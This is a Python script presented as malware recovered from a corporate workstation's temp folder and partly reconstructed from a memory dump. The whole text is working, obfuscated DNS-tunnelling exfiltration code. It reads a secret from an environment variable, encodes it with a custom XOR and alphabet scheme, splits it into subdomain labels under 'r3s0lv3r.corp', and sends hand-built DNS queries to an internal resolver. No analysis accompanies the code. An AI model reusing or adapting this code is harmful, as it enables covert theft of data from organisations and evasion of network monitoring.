#!/usr/bin/env python3
# Recovered from: \\CORP-WS-105\C$\Users\jdoe\AppData\Local\Temp\.svc_upd.py
# Hash: sha256:3f8a1b7c9d2e4f6a0b5c8d1e3f7a9b2c4d6e8f0a1b3c5d7e9f1a2b4c6d8e0f2a
# Note: partially reconstructed from memory dump

import socket,struct,sys,os

_p=lambda s,n=8:[s[i:i+n]for i in range(0,len(s),n)]
_k=lambda i:((0x4b^i)*55+173)&0xff
_a=bytes([0x4e,0x52,0x59,0x57,0x53,0x4b,0x4d,0x42,
          0x56,0x44,0x48,0x58,0x41,0x43,0x47,0x54]).decode()
_e=lambda d:''.join(
    [_a[((b^_k(i))>>4)&0xf]+_a[(b^_k(i))&0xf]
     for i,b in enumerate(d if isinstance(d,bytes) else d.encode())]
)

def _x(data,sid=0xcafe,h='r3s0lv3r.corp'):
    enc=_e(data)
    lbs=_p(enc)
    dom='.'.join(lbs)+'.%04x.%s'%(sid,h)
    s=socket.socket(socket.AF_INET,socket.SOCK_DGRAM)
    hd=struct.pack('>HHHHHH',0xbeef,0x0100,1,0,0,0)
    qn=b''.join(bytes([len(x)])+x.encode() for x in dom.split('.'))+b'\x00'
    s.sendto(hd+qn+struct.pack('>HH',1,1),('10.10.0.1',53))
    s.close()

if __name__=='__main__':
    _s=os.environ.get('_CFG','')
    _s or sys.exit(1)
    _x(_s.encode())
